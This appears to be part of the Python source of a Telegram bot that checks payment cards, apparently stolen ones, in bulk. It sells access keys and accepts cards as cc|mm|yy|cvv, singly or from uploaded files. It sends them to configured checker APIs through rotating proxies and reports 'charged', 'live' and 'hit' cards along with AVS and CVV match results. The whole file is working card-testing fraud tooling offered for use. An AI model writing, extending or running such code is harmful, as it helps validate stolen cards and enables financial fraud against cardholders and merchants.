    cards = [normalize_card(l) for l in lines]; cards = [c for c in cards if c]
    if not cards: await m.reply("No valid cards."); return
    uid = m.from_user.id
    if SESSIONS.get(uid, {}).get("running"): await m.reply("Session running."); return
    SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_mass_check(bot, uid, m.chat.id, cards, m))

# ─── NEW: AVS commands ────────────────────────────────────────
@router.message(Command("avs"))
async def cmd_avs(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/avs cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs configured. Admin must add via /addavsapi."); return
    uid = m.from_user.id
    if AVS_SESSIONS.get(uid, {}).get("running"): await m.reply("AVS session running."); return
    AVS_SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_avs_check(bot, uid, m.chat.id, [card], m))

@router.message(Command("mavs"))
async def cmd_mavs(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs configured."); return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e: await m.reply(f"Failed: {e}"); return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send cards one per line, or reply to a .txt file."); return
    cards = [normalize_card(l) for l in lines]; cards = [c for c in cards if c]
    if not cards: await m.reply("No valid cards."); return
    uid = m.from_user.id
    if AVS_SESSIONS.get(uid, {}).get("running"): await m.reply("AVS session running."); return
    AVS_SESSIONS[uid] = {"running": True, "cancel": False}
    asyncio.create_task(run_avs_check(bot, uid, m.chat.id, cards, m))

# ─── NEW: feedback & broadcast ────────────────────────────────
@router.message(Command("fb"))
async def cmd_fb(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    await handle_feedback(bot, m)

@router.message(Command("bc"))
async def cmd_bc(m: Message):
    if not is_admin(m.from_user.id): return
    await run_broadcast(bot, m)

@router.message(Command("setpublicgc"))
async def cmd_setpublicgc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/setpublicgc -100xxxxxxxxxx</code>"); return
    try: gc_id = int(args[1].strip())
    except ValueError: await m.reply("Invalid chat id."); return
    STATE["public_gc"] = gc_id; save_state()
    await m.reply(f"Public GC set: <code>{gc_id}</code>")

@router.message(Command("addavsapi"))
async def cmd_addavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addavsapi https://avs-endpoint/</code>"); return
    url = args[1].strip()
    if url not in STATE["avs_apis"]:
        STATE["avs_apis"].append(url); save_state()
    await m.reply(f"AVS API added. Total: <b>{len(STATE['avs_apis'])}</b>")

@router.message(Command("listavsapi"))
async def cmd_listavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE.get("avs_apis"): await m.reply("No AVS APIs."); return
    lines = [f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["avs_apis"])]
    await m.reply("AVS APIs\n" + "\n".join(lines))

@router.message(Command("rmavsapi"))
async def cmd_rmavsapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/rmavsapi &lt;index or url&gt;</code>"); return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["avs_apis"]):
            removed = STATE["avs_apis"].pop(idx); save_state()
            await m.reply(f"Removed <code>{removed}</code>")
        else: await m.reply("Index out of range.")
    else:
        if arg in STATE["avs_apis"]:
            STATE["avs_apis"].remove(arg); save_state()
            await m.reply(f"Removed <code>{arg}</code>")
        else: await m.reply("URL not found.")

# ─── existing user commands ───────────────────────────────────
@router.message(Command("stats"))
async def cmd_stats(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    stats = STATE["user_stats"].get(str(m.from_user.id))
    avs_stats = STATE["avs_user_stats"].get(str(m.from_user.id))
    if not stats and not avs_stats: await m.reply("No sessions yet."); return
    total = stats.get("total_cards", 0) if stats else 0
    hits = stats.get("total_hits", 0) if stats else 0
    rate = f"{hits / total * 100:.2f}%" if total else "—"
    lines = ["Your Stats", "━━━━━━━━━━━━━━━━━━━━━"]
    if stats:
        lines += [f"Check Sessions → {stats.get('sessions', 0)}",
                  f"Check Cards → {total}", f"💎 Hits → {hits}",
                  f"✅ Live → {stats.get('total_live', 0)}",
                  f"⛨ 3D → {stats.get('total_3d', 0)}",
                  f"Hit rate → {rate}"]
    if avs_stats:
        lines += ["", "AVS Stats",
                  f"AVS Sessions → {avs_stats.get('sessions', 0)}",
                  f"AVS Cards → {avs_stats.get('total', 0)}",
                  f"💎 Hits → {avs_stats.get('hits', 0)}",
                  f"⚡ Partial → {avs_stats.get('partial', 0)}"]
    await m.reply("\n".join(lines))

@router.message(Command("session"))
async def cmd_session(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    for name, content in last["files"].items():
        if not content.strip(): continue
        await m.answer_document(BufferedInputFile(content.encode("utf-8"), filename=name),
                                caption=name, parse_mode=ParseMode.HTML)
    await m.reply(f"Resent {len(last['files'])} files from {last['sid']}.")

@router.message(Command("top"))
@router.message(Command("hits"))
async def cmd_top(m: Message):
    if not has_access(m.from_user.id): await m.reply("No access."); return
    last = LAST_SESSIONS.get(m.from_user.id)
    if not last: await m.reply("No previous session."); return
    hits = last.get("hits", [])
    if not hits: await m.reply("No hits in last session."); return
    lines = [f"Top Hits ({len(hits)})", "━━━━━━━━━━━━━━━━━━━━━"]
    for i, h in enumerate(hits[:20], 1):
        price = f"${h['price']} {h['currency']}" if h.get("price") != "?" else "N/A"
        lines.append(f"{i}. <code>{h['card']}</code>")
        lines.append(f"   {h['response']} · {price} · {h['gateway']}")
    if len(hits) > 20: lines.append(f"\n+{len(hits) - 20} more...")
    await m.reply("\n".join(lines))

# ─── admin ────────────────────────────────────────────────────
@router.message(Command("panel"))
async def cmd_panel(m: Message):
    if not is_admin(m.from_user.id): return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="Add AVS API", callback_data="admin_addavsapi"),
         InlineKeyboardButton(text="List AVS APIs", callback_data="admin_listavsapi")],
        [InlineKeyboardButton(text="Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="Set Public GC", callback_data="admin_setpublicgc")],
        [InlineKeyboardButton(text="Set Image", callback_data="admin_setimage"),
         InlineKeyboardButton(text="Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])
    await m.answer("Admin Panel", reply_markup=kb)

@router.message(Command("genkey"))
async def cmd_genkey(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1); count = 1
    if len(args) > 1 and args[1].isdigit(): count = min(int(args[1]), 50)
    keys = []
    for _ in range(count):
        k = gen_key()
        STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
        keys.append(k)
    save_state()
    await m.reply(f"Generated {count} key(s)\n" + "\n".join(f"<code>{k}</code>" for k in keys))

@router.message(Command("addapi"))
async def cmd_addapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/addapi https://endpoint.url/</code>"); return
    url = args[1].strip()
    if url not in STATE["apis"]: STATE["apis"].append(url); save_state()
    await m.reply(f"API added. Total: <b>{len(STATE['apis'])}</b>")

@router.message(Command("api"))
async def cmd_api(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]: await m.reply("No APIs."); return
    await m.reply("API Endpoints\n" + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])))

@router.message(Command("rmapi"))
async def cmd_rmapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/rmapi &lt;index or url&gt;</code>"); return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["apis"]):
            removed = STATE["apis"].pop(idx); save_state()
            await m.reply(f"Removed <code>{removed}</code>")
        else: await m.reply("Index out of range.")
    else:
        if arg in STATE["apis"]: STATE["apis"].remove(arg); save_state(); await m.reply(f"Removed <code>{arg}</code>")
        else: await m.reply("URL not found.")

@router.message(Command("laudapromax"))
async def cmd_gc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/laudapromax -100xxxxxxxxxx</code>"); return
    try: gc_id = int(args[1].strip())
    except ValueError: await m.reply("Invalid chat id."); return
    STATE["admin_gc"] = gc_id; save_state()
    await m.reply(f"Admin GC: <code>{gc_id}</code>")

@router.message(Command("setimage"))
async def cmd_setimage(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.photo:
        await m.reply("Reply to a photo with /setimage"); return
    STATE["welcome_image"] = m.reply_to_message.photo[-1].file_id; save_state()
    await m.reply("Image set.")

@router.message(Command("rmimage"))
async def cmd_rmimage(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["welcome_image"] = None; save_state(); await m.reply("Image removed.")

@router.message(Command("users"))
async def cmd_users(m: Message):
    if not is_admin(m.from_user.id): return
    users = STATE.get("users", {})
    if not users: await m.reply("No users."); return
    await m.reply("Users\n" + "\n".join(f"<code>{uid}</code> — access={info.get('access')}"
                                         for uid, info in list(users.items())[:50]))

@router.message(Command("apiprobe"))
async def cmd_apiprobe(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2: await m.reply("Usage: <code>/apiprobe cc|mm|yy|cvv</code>"); return
    card = normalize_card(args[1].strip())
    if not card: await m.reply("Invalid format."); return
    if not STATE["apis"]: await m.reply("No API."); return
    if not STATE["alive_proxies"]: await m.reply("No alive proxies."); return
    proxy = random.choice(STATE["alive_proxies"])
    cc, mm, yy, cvv = card.split("|")
    url = f"{STATE['apis'][0].rstrip('/')}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
    await m.reply(f"Probing...\n<code>{url}</code>")
    try:
        async with aiohttp.ClientSession() as http:
            async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                await m.reply(f"Status: {r.status}\nRaw:\n<code>{(await r.text())[:1000]}</code>")
    except Exception as e: await m.reply(f"Error: <code>{e}</code>")

@router.message(Command("pxystats"))
async def cmd_pxystats(m: Message):
    if not is_admin(m.from_user.id): return
    stats = STATE.get("proxy_stats", {})
    if not stats: await m.reply("No proxy stats."); return
    lines = ["Proxy Quality (top 20)\n━━━━━━━━━━━━━━━━━━━━━"]
    sorted_stats = sorted(stats.items(), key=lambda x: x[1].get("total", 0), reverse=True)[:20]
    for proxy, s in sorted_stats:
        total = s.get("total", 0)
        if total == 0: continue
        hits = s.get("hits", 0)
        unk = int(s["unknown"] / total * 100); err = int(s["error"] / total * 100)
        good = int(s["good"] / total * 100); consec = s.get("consec_error", 0)
        flag = "❌" if consec >= PROXY_CONSEC_ERROR_LIMIT else ("⚠️" if consec >= 3 else "✅")
        lines.append(f"{flag} <code>{proxy_display(proxy)}</code> — total={total} hits={hits} good={good}% unk={unk}% err={err}%")
    await m.reply("\n".join(lines))

@router.message(Command("apistats"))
async def cmd_apistats(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]: await m.reply("No APIs."); return
    lines = ["API Stats\n━━━━━━━━━━━━━━━━━━━━━"]
    for ep in STATE["apis"]:
        st = API_STATS.get(ep, {}); calls = st.get("calls", 0); errors = st.get("errors", 0)
        rl = st.get("429", 0); cd = st.get("cooldown_until", 0)
        cd_str = f" (cooldown {int(cd - time.time())}s)" if cd > time.time() else ""
        err_pct = f"{errors / calls * 100:.1f}%" if calls else "—"
        lines.append(f"<code>{ep[:50]}</code>\n  calls={calls} errors={errors} ({err_pct}) 429s={rl}{cd_str}")
    await m.reply("\n".join(lines))

@router.message(Command("resetpxystats"))
async def cmd_resetpxystats(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["proxy_stats"] = {}; save_state(); await m.reply("Proxy stats cleared.")

@router.message(Command("pxypurge"))
async def cmd_pxypurge(m: Message):
    if not is_admin(m.from_user.id): return
    removed = purge_dead_proxies()
    if not removed: await m.reply("No dead proxies."); return
    await m.reply(f"Purged {len(removed)}:\n" + "\n".join(f"• {proxy_display(p)} — {r}" for p, r in removed[:20]))

@router.message(Command("pendingfb"))
async def cmd_pendingfb(m: Message):
    if not is_admin(m.from_user.id): return
    pending = STATE.get("feedback_pending", [])
    if not pending: await m.reply("No pending feedback."); return
    lines = [f"Pending Feedback ({len(pending)})", "━━━━━━━━━━━━━━━━━━━━━"]
    for fb in pending[:20]:
        lines.append(f"#{fb['id']} — @{fb['username']} — {fb['text'][:50]}")
    await m.reply("\n".join(lines))

# ─── backup / restore ─────────────────────────────────────────
def build_backup_payload() -> dict:
    return {
        "bot": "FUN BOT", "version": 13,
        "exported_at": datetime.utcnow().isoformat() + "Z",
        "admin_id": ADMIN_ID,
        "state": {
            "apis": STATE.get("apis", []),
            "avs_apis": STATE.get("avs_apis", []),
            "keys": STATE.get("keys", {}),
            "proxies": STATE.get("proxies", []),
            "alive_proxies": STATE.get("alive_proxies", []),
            "welcome_image": STATE.get("welcome_image"),
            "admin_gc": STATE.get("admin_gc"),
            "public_gc": STATE.get("public_gc"),
            "users": STATE.get("users", {}),
        },
    }

@router.message(Command("backup"))
async def cmd_backup(m: Message):
    if not is_admin(m.from_user.id): return
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    summary = (
        f"Backup\n━━━━━━━━━━━━━━━━━━━━━\n"
        f"APIs: {len(payload['state']['apis'])}\n"
        f"AVS APIs: {len(payload['state']['avs_apis'])}\n"
        f"Keys: {len(payload['state']['keys'])}\n"
        f"Proxies: {len(payload['state']['proxies'])}\n"
        f"Alive: {len(payload['state']['alive_proxies'])}\n"
        f"Users: {len(payload['state']['users'])}\n"
        f"Admin GC: <code>{payload['state']['admin_gc'] or '—'}</code>\n"
        f"Public GC: <code>{payload['state']['public_gc'] or '—'}</code>"
    )
    await m.answer_document(document=BufferedInputFile(blob, filename=f"funbot_backup_{stamp}.json"),
                            caption=summary, parse_mode=ParseMode.HTML)

@router.message(Command("restore"))
async def cmd_restore(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.document:
        await m.reply("Reply to backup JSON with <code>/restore</code>"); return
    doc = m.reply_to_message.document
    if not doc.file_name or not doc.file_name.endswith(".json"):
        await m.reply("Must be .json."); return
    try:
        file = await bot.get_file(doc.file_id)
        content = await bot.download_file(file.file_path)
        data = json.loads(content.read().decode("utf-8"))
    except Exception as e: await m.reply(f"Failed: <code>{e}</code>"); return
    if not isinstance(data, dict) or "state" not in data: await m.reply("Invalid backup."); return
    st = data["state"]
    if not isinstance(st, dict): await m.reply("Corrupt."); return
    restored = []
    for field, expected in [("apis", list), ("avs_apis", list), ("keys", dict),
                             ("proxies", list), ("alive_proxies", list), ("users", dict)]:
        if field in st and isinstance(st[field], expected):
            STATE[field] = st[field]; restored.append(f"{field}({len(st[field])})")
    if "welcome_image" in st: STATE["welcome_image"] = st["welcome_image"]
    if "admin_gc" in st: STATE["admin_gc"] = st["admin_gc"]
    if "public_gc" in st: STATE["public_gc"] = st["public_gc"]
    save_state()
    await m.reply(f"Restore complete\nRestored: {', '.join(restored) or 'nothing'}")

# ─── callbacks ────────────────────────────────────────────────
@router.callback_query(F.data == "menu_profile")
async def cb_profile(c: CallbackQuery):
    uid = c.from_user.id
    info = STATE["users"].get(str(uid), {})
    text = (f"Profile\n━━━━━━━━━━━━━━━━━━━━━\nID: <code>{uid}</code>\n"
            f"Access: {'Yes' if info.get('access') else 'No'}\n"
            f"Key: <code>{info.get('key') or '—'}</code>\n"
            f"Proxies: {len(STATE.get('proxies', []))}\n"
            f"APIs: {len(STATE.get('apis', []))}\n"
            f"AVS APIs: {len(STATE.get('avs_apis', []))}")
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_stats")
async def cb_stats(c: CallbackQuery):
    stats = STATE["user_stats"].get(str(c.from_user.id))
    avs_stats = STATE["avs_user_stats"].get(str(c.from_user.id))
    if not stats and not avs_stats:
        text = "Your Stats\n━━━━━━━━━━━━━━━━━━━━━\nNo sessions yet."
    else:
        lines = ["Your Stats", "━━━━━━━━━━━━━━━━━━━━━"]
        if stats:
            total = stats.get("total_cards", 0); hits = stats.get("total_hits", 0)
            rate = f"{hits / total * 100:.2f}%" if total else "—"
            lines += [f"Check Sessions → {stats.get('sessions', 0)}", f"Cards → {total}",
                      f"💎 Hits → {hits}", f"✅ Live → {stats.get('total_live', 0)}",
                      f"⛨ 3D → {stats.get('total_3d', 0)}", f"Hit rate → {rate}"]
        if avs_stats:
            lines += ["", "AVS Stats", f"Sessions → {avs_stats.get('sessions', 0)}",
                      f"Cards → {avs_stats.get('total', 0)}",
                      f"💎 Hits → {avs_stats.get('hits', 0)}",
                      f"⚡ Partial → {avs_stats.get('partial', 0)}"]
        text = "\n".join(lines)
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_commands")
async def cb_commands(c: CallbackQuery):
    text = ("Commands\n━━━━━━━━━━━━━━━━━━━━━\n"
            "/sh cc|mm|yy|cvv — single CC\n/msh — mass check\n"
            "/avs cc|mm|yy|cvv — single AVS\n/mavs — mass AVS\n"
            "/proxy — add proxies\n/chkpxy — validate\n/rmpxy — remove\n"
            "/stop — stop session\n/stats — your stats\n/session — resend files\n"
            "/top — top hits\n/fb — submit feedback\n/redeem &lt;key&gt; — redeem")
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_pricing")
async def cb_pricing(c: CallbackQuery):
    await c.message.edit_text("Pricing\n━━━━━━━━━━━━━━━━━━━━━\nContact admin.\nDev → Not found",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_dev")
async def cb_dev(c: CallbackQuery):
    await c.message.edit_text("Dev\n━━━━━━━━━━━━━━━━━━━━━\nNot found.",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_support")
async def cb_support(c: CallbackQuery):
    await c.message.edit_text("Support\n━━━━━━━━━━━━━━━━━━━━━\nContact admin.",
                              reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                                  [InlineKeyboardButton(text="Back", callback_data="menu_back")]
                              ]))
    await c.answer()

@router.callback_query(F.data == "menu_back")
async def cb_back(c: CallbackQuery):
    try:
        if c.message.photo:
            await c.message.edit_caption(caption=welcome_text(), reply_markup=welcome_kb())
        else: await c.message.edit_text(welcome_text(), reply_markup=welcome_kb())
    except Exception: await c.message.answer(welcome_text(), reply_markup=welcome_kb())
    await c.answer()

@router.callback_query(F.data == "close")
async def cb_close(c: CallbackQuery):
    try: await c.message.delete()
    except Exception: pass
    await c.answer()

@router.callback_query(F.data == "sess_stop")
async def cb_sess_stop(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await c.answer("Stopping...")
    else: await c.answer("Nothing running.")

@router.callback_query(F.data == "avs_stop")
async def cb_avs_stop(c: CallbackQuery):
    sess = AVS_SESSIONS.get(c.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True; await c.answer("Stopping AVS...")
    else: await c.answer("Nothing running.")

@router.callback_query(F.data.startswith("sess_"))
async def cb_sess_view(c: CallbackQuery):
    sess = SESSIONS.get(c.from_user.id)
    if not sess: await c.answer("No active session."); return
    data = c.data; attempts_map = sess.get("attempt_map", {})
    results = [r for card, r in sess.get("results", {}).items()
               if is_final(r, attempts_map.get(card, 1))]
    if data == "sess_all": group, label = results, "All"
    elif data == "sess_charged": group = [r for r in results if r["category"] == "CHARGED"]; label = "Charged"
    elif data == "sess_approved": group = [r for r in results if r["category"] in ("CHARGED", "LIVE")]; label = "Approved"
    else: await c.answer(); return
    if not group: await c.answer(f"No {label} cards yet."); return
    lines = [f"{label} ({len(group)})", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> → {r['response']}")
    text = "\n".join(lines)
    if len(text) > 3800: text = text[:3800] + "\n..."
    await c.message.answer(text); await c.answer()

@router.callback_query(F.data.startswith("avs_"))
async def cb_avs_view(c: CallbackQuery):
    sess = AVS_SESSIONS.get(c.from_user.id)
    if not sess: await c.answer("No AVS session."); return
    data = c.data; attempts_map = sess.get("attempt_map", {})
    results = [r for card, r in sess.get("results", {}).items()
               if not avs_needs_retry(r, attempts_map.get(card, 1))]
    if data == "avs_all": group, label = results, "All"
    elif data == "avs_hit": group = [r for r in results if r.get("category") == "HIT"]; label = "Hit"
    elif data == "avs_partial": group = [r for r in results if r.get("category") == "PARTIAL"]; label = "Partial"
    else: await c.answer(); return
    if not group: await c.answer(f"No {label} cards yet."); return
    lines = [f"{label} ({len(group)})", ""]
    for r in group[:40]:
        lines.append(f"<code>{r['card']}</code> → AVS:{r.get('avs','U')} CVV:{r.get('cvv','U')}")
    text = "\n".join(lines)
    if len(text) > 3800: text = text[:3800] + "\n..."
    await c.message.answer(text); await c.answer()

@router.callback_query(F.data.startswith("fb_"))
async def cb_fb(c: CallbackQuery):
    if c.data.startswith("fb_approve_"): await admin_review_fb(c, approve=True)
    elif c.data.startswith("fb_reject_"): await admin_review_fb(c, approve=False)
    else: await c.answer()

@router.callback_query(F.data == "admin_panel")
async def cb_admin_panel(c: CallbackQuery):
    if not is_admin(c.from_user.id): await c.answer("Not available.", show_alert=False); return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="Add AVS API", callback_data="admin_addavsapi"),
         InlineKeyboardButton(text="List AVS APIs", callback_data="admin_listavsapi")],
        [InlineKeyboardButton(text="Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="Set Public GC", callback_data="admin_setpublicgc")],
        [InlineKeyboardButton(text="Set Image", callback_data="admin_setimage"),
         InlineKeyboardButton(text="Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="Backup", callback_data="admin_backup")],
        [InlineKeyboardButton(text="Close", callback_data="close")],
    ])
    try: await c.message.edit_text("Admin Panel", reply_markup=kb)
    except Exception: await c.message.answer("Admin Panel", reply_markup=kb)
    await c.answer()

@router.callback_query(F.data == "admin_genkey")
async def cb_admin_genkey(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    k = gen_key(); STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
    save_state(); await c.message.answer(f"<code>{k}</code>"); await c.answer()

@router.callback_query(F.data == "admin_listkeys")
async def cb_admin_listkeys(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    keys = STATE.get("keys", {})
    if not keys: await c.answer("No keys."); return
    lines = [f"{'✅' if v.get('used') else '🟢'} <code>{k}</code>" for k, v in list(keys.items())[-30:]]
    await c.message.answer("Keys\n" + "\n".join(lines)); await c.answer()

@router.callback_query(F.data == "admin_addapi")
async def cb_admin_addapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addapi https://endpoint.url/</code>"); await c.answer()

@router.callback_query(F.data == "admin_listapis")
async def cb_admin_listapis(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE["apis"]: await c.answer("No APIs."); return
    await c.message.answer("APIs\n" + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])))
    await c.answer()

@router.callback_query(F.data == "admin_addavsapi")
async def cb_admin_addavsapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/addavsapi https://avs-endpoint/</code>"); await c.answer()

@router.callback_query(F.data == "admin_listavsapi")
async def cb_admin_listavsapi(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    if not STATE.get("avs_apis"): await c.answer("No AVS APIs."); return
    await c.message.answer("AVS APIs\n" + "\n".join(f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["avs_apis"])))
    await c.answer()

@router.callback_query(F.data == "admin_setgc")
async def cb_admin_setgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/laudapromax -100xxxxxxxxxx</code>"); await c.answer()

@router.callback_query(F.data == "admin_setpublicgc")
async def cb_admin_setpublicgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/setpublicgc -100xxxxxxxxxx</code>"); await c.answer()

@router.callback_query(F.data == "admin_setimage")
async def cb_admin_setimage(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Reply to photo with <code>/setimage</code>"); await c.answer()

@router.callback_query(F.data == "admin_users")
async def cb_admin_users(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    users = STATE.get("users", {})
    if not users: await c.answer("No users."); return
    await c.message.answer("Users\n" + "\n".join(f"<code>{uid}</code> — {'✅' if info.get('access') else '❌'}"
                                                  for uid, info in list(users.items())[:50]))
    await c.answer()

@router.callback_query(F.data == "admin_backup")
async def cb_admin_backup(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    await c.message.answer_document(
        document=BufferedInputFile(blob, filename=f"funbot_backup_{stamp}.json"),
        caption="Backup — reply with /restore to restore.", parse_mode=ParseMode.HTML,
    )
    await c.answer()

# ═══════════════════════════════════════════════════════════════
# HEALTH & MAIN
# ═══════════════════════════════════════════════════════════════
async def health(request):
    return web.json_response({"status": "ok", "uptime": int(time.time())})

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health); app.router.add_get("/health", health)
    runner = web.AppRunner(app); await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT); await site.start()
    log.info(f"Health server on :{PORT}")

async def main():
    if not BOT_TOKEN: raise SystemExit("BOT_TOKEN env required")
    await start_health_server()
    log.info(f"Starting bot... conc={CONCURRENCY} avs_conc={AVS_CONCURRENCY}")
    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())

if __name__ == "__main__":
    asyncio.run(main())
